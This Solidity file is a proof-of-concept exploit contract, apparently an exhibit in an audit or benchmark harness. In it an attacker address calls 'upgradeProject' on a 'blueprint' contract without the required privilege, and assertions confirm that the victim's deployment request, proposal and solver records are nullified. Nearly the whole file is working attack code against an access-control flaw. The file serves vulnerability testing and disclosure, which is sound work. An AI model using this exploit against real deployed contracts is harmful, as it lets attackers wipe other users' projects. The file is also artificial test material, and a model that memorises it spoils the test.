// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_421_L00_r1 is ExhibitHarness {
    address internal constant ALICE = address(0xA11CE1);
    address internal constant BOB = address(0xB0B);

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER_URL = "https://server.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(ALICE);
        _attacker(BOB);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x123456));
        _createAliceDeployment(pid);

        (,, bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "deployment request not created");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")),
            pid
        );
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment request not nullified");
        assertEq(proposalId, bytes32(0), "proposal request not nullified");
        assertEq(solver, address(0), "solver not nullified");
    }

    function _createAliceDeployment(bytes32 pid) private {
        vm.prank(ALICE);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, SERVER_URL);
        require(reqId != bytes32(0), "request id zero");
    }
}
